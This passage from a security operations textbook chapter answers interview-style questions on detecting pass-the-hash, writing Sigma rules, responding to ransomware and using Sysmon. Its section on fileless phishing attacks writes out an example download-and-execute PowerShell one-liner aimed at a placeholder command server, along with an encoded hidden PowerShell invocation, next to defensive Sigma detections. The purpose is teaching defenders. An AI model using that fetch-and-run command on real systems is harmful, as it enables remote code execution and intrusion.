- Especially if the source is a workstation (not a server/service account)
```

**2. Explicit credential logon (Event 4648):**
PtH tools often trigger 4648 events (logon with explicit credentials). A sequence of 4648 events from the same source to multiple targets in short succession is suspicious.

**3. New logon type 9 (NewCredentials) following 4648:**
When using runas /netonly (common PtH technique), a LogonType 9 event is created. This doesn't validate credentials locally but uses them for network access. Unusual NewCredentials logons, especially with admin accounts, warrant investigation.

**4. Correlating with initial compromise indicators:**
PtH follows credential theft. If Mimikatz was detected (Sysmon Event 10, lsass.exe access) followed within 30 minutes by authentication to multiple hosts — this is a strong PtH signal.

**5. Lateral tool artifacts:**
Tools used for PtH (Impacket psexec, crackmapexec, Metasploit smb/psexec) create distinctive artifacts:
- Service installation (Event 7045) for temporary PSEXESVC.exe
- Named pipe creation (Sysmon Event 17): \\target\ADMIN$\PSEXESVC or similar
- Remote service execution with unusual binary paths

**Mitigations:** LAPS (unique local admin passwords), Credential Guard, disabling NTLM, using Kerberos, restricting local admin privileges.

---

**Q6: What is a Sigma rule, and why is it important for detection engineering?**

Sigma is an open-source, vendor-neutral rule format for detection rules. It's important because it solves the SIEM fragmentation problem: every SIEM platform (Splunk, Elastic, Sentinel, QRadar, ArcSight) has its own proprietary query language. Without Sigma, a detection engineer must write the same rule five times in five different languages.

With Sigma, you write the rule once in a simple YAML format, and the sigmac or pySigma converter translates it to any target SIEM platform.

**Structure of a Sigma rule:**
```yaml
title: [Human-readable name]
status: [stable/test/experimental]
description: [What this detects and why]
references: [ATT&CK links, CVE, blog posts]
tags: [ATT&CK technique IDs, e.g., attack.t1059.001]
logsource: [What log source - Windows/Linux/network]
  category: [process_creation/network_connection/etc]
  product: [windows/linux/aws/etc]
detection:
  selection: [What to match - field: value pairs]
  filter: [What to exclude - reduce false positives]
  condition: [Logic combining selection and filter]
falsepositives: [Known legitimate triggers]
level: [critical/high/medium/low/informational]
```

**Why Sigma matters:**
1. **Portability:** Write once, deploy anywhere
2. **Sharing:** Community shares Sigma rules (SigmaHQ has thousands)
3. **ATT&CK mapping:** Rules tagged to ATT&CK techniques for coverage tracking
4. **Version control:** YAML in git = proper change management
5. **Testing:** Rules can be validated before conversion
6. **Vendor independence:** Not locked to a specific SIEM

**In practice:** Most detection engineering teams now maintain their detection rule library in Sigma format, converting to their native SIEM format as part of CI/CD pipeline. When the organization changes SIEM vendors, the Sigma library migrates automatically.

---

**Q7: Describe a SOC playbook for a ransomware incident.**

A ransomware playbook provides step-by-step procedures ensuring consistent, rapid response when ransomware is detected.

**Trigger:** Alert fires — mass file encryption detected (file extension changes, VSS deletion, ransomware note creation)

**Phase 1: IMMEDIATE (0-15 minutes)**
1. Acknowledge alert, create incident ticket (Priority: Critical)
2. Identify affected system(s) from alert
3. IMMEDIATELY isolate via EDR: "Contain Host" or "Network Isolate" — this is the most critical action to prevent spread
4. Notify SOC manager and incident response team
5. Do NOT notify the affected user yet (prevents panic, tipping off insider if applicable)

**Phase 2: SCOPING (15-60 minutes)**
1. Determine initial access vector: phishing? Exposed RDP? Vulnerable service?
2. Identify patient zero: which system first showed encryption/ransom note?
3. Query SIEM: did any other systems connect to patient zero recently?
4. Check for lateral movement: did the ransomware spread to other systems?
5. Identify which data was encrypted: can you determine scope from file system logs?
6. Check backup integrity: are backups intact? Were VSS copies deleted?

**Phase 3: ERADICATION (1-4 hours)**
1. Hunt for additional compromised systems using IOCs from patient zero
2. Identify and remove persistence mechanisms (scheduled tasks, services, registry keys)
3. If active attacker (hands-on-keyboard), prioritize finding all compromised accounts
4. Reset all potentially compromised credentials
5. Revoke active sessions for compromised accounts

**Phase 4: RECOVERY**
1. Restore from clean backups (verify backups are clean before restoration)
2. Rebuild compromised systems from scratch if backups unavailable or compromised
3. Verify all persistence mechanisms removed before reconnecting to network

**Phase 5: POST-INCIDENT**
1. Root cause analysis: how did they get in? What failed?
2. Update detection rules based on this specific ransomware's IOCs and techniques
3. Share IOCs with ISAC and threat intelligence community
4. Lessons learned report with remediation of security gaps that enabled the attack

---

**Q8: What is the difference between threat hunting and SIEM monitoring?**

SIEM monitoring is reactive — it fires alerts based on pre-written rules when known-bad patterns are observed. It's bounded by the detection rules that exist: if you haven't written a rule for a technique, that technique goes undetected. Monitoring waits for the signal.

Threat hunting is proactive — hunters actively search for evidence of attacker activity that existing detection rules haven't flagged. It's hypothesis-driven: start with an educated guess about what attacker behavior might look like, then search historical data to confirm or refute that hypothesis. Hunting pushes beyond the rules that exist.

**Concrete difference:**

SIEM monitoring detects: Known-bad PowerShell patterns you've already written rules for.

Threat hunting discovers: A novel PowerShell obfuscation technique your rules don't catch — because a hunter says "attackers might use PowerShell in ways we haven't detected yet" and proactively searches logs for unusual PowerShell behavior.

**Relationship between them:**

Hunting and monitoring are complementary and feed each other. A successful hunt that finds malicious behavior should produce a new detection rule — so next time that technique is used, monitoring catches it automatically. Hunting then explores new territory rather than re-hunting already-covered techniques.

Monitoring = defending against yesterday's attacks
Hunting = defending against today's and tomorrow's attacks

---

**Q9: How does Sysmon improve Windows security monitoring, and which Event IDs are most valuable?**

Sysmon (System Monitor) is a free Microsoft Sysinternals driver and service that supplements Windows event logging with dramatically richer security telemetry. By default, Windows event logging misses critical security-relevant events — Sysmon fills these gaps.

**The core problem Sysmon solves:**
Windows Event 4688 (Process Create) logs process creation but, until recently, didn't log the full command line. Even with command line logging enabled, it doesn't log which DLLs a process loaded, which processes accessed other processes' memory, which DNS queries were made, or network connections per-process.

Sysmon adds all of this.

**Most valuable Sysmon Event IDs:**

**Event 1 (Process Create):** Full process creation with complete command line, hash of the binary, parent process, and parent command line. Enables detection of encoded PowerShell, LOLBin abuse, unusual parent-child relationships.

**Event 3 (Network Connection):** Per-process network connection logging. Standard netflow logs show connections but not which process made them. Sysmon Event 3 shows: powershell.exe -> 185.220.101.45:443 — immediately suspicious. Without Sysmon, you'd see the connection but not the process.

**Event 8 (CreateRemoteThread):** The definitive process injection indicator. When malware injects shellcode into another process, it uses CreateRemoteThread or NtCreateThreadEx. Nearly all legitimate CreateRemoteThread usage is by debuggers or specific developer tools — in production environments, it's almost always an attack.

**Event 10 (ProcessAccess):** One process opening a handle to another's memory. The credential dumping detection: lsass.exe as the target with PROCESS_VM_READ access rights = Mimikatz or similar tool.

**Event 22 (DNS Query):** Every DNS lookup made by every process. Enables: detecting processes that shouldn't be querying external DNS, identifying C2 beaconing via DNS, finding DGA malware.

---

**Q10: How would you design a detection for a fileless PowerShell attack delivered via a phishing email?**

Fileless attacks leave no file on disk — malware exists only in memory. Traditional file-scanning antivirus is completely blind to these attacks. Detection must focus on behavior.

**Attack chain for fileless PowerShell:**
1. User receives phishing email with macro-enabled Office document
2. User enables macros (or attacker uses auto-executing macro)
3. Macro runs PowerShell: `powershell -nop -w hidden -enc [base64_payload]`
4. PowerShell downloads second-stage from internet: `IEX (New-Object Net.WebClient).DownloadString('http://c2.evil.com/stage2.ps1')`
5. Stage 2 runs entirely in memory — installs Cobalt Strike beacon, no file written to disk

**Detection layers:**

**Layer 1 — Office spawning PowerShell (Sysmon Event 1):**
```yaml
# Sigma rule:
detection:
  selection:
    ParentImage|contains:
      - 'WINWORD.EXE'
      - 'EXCEL.EXE'
      - 'POWERPNT.EXE'
      - 'OUTLOOK.EXE'
    Image|endswith: '\powershell.exe'
  condition: selection
```

**Layer 2 — PowerShell with encoded command (Sysmon Event 1 or Windows Event 4688):**
```yaml
detection:
  selection:
    Image|endswith: '\powershell.exe'
    CommandLine|contains:
      - '-enc '
      - '-EncodedCommand'
      - '-e '
  condition: selection
```

**Layer 3 — PowerShell Script Block Logging (Event ID 4104):**
Enable PowerShell Script Block Logging (GPO: Computer Configuration -> Administrative Templates -> Windows Components -> Windows PowerShell -> Turn on PowerShell Script Block Logging). This logs the actual decoded PowerShell code, even if it was encoded on the command line.

```
Event 4104 logs: IEX (New-Object Net.WebClient).DownloadString('...')
This reveals the decoded payload even when execution was encoded
```

**Layer 4 — Network connection from PowerShell (Sysmon Event 3):**
```yaml
detection:
  selection:
    Image|endswith: '\powershell.exe'
    DestinationPort:
      - 80
      - 443
    Initiated: 'true'
  filter:
    DestinationHostname|endswith:
      - '.microsoft.com'
      - '.windowsupdate.com'
      - '.office.com'
  condition: selection and not filter
```

**Layer 5 — AMSI (Antimalware Scan Interface):**
Enable AMSI logging — it intercepts all script execution (PowerShell, VBScript, JavaScript) and passes content to AV/EDR for scanning. Even fileless scripts get scanned. AMSI bypasses exist, but should still be deployed.

**Correlation alert:**
Highest confidence when combining: (Office spawned PowerShell) AND (encoded command) AND (outbound network connection to new/rare external IP) within 5-minute window = near-certain phishing-delivered fileless attack. Alert: Critical. Action: Isolate host immediately.

---

*End of Chapter 21 — Security Operations Center (SOC) & SIEM*
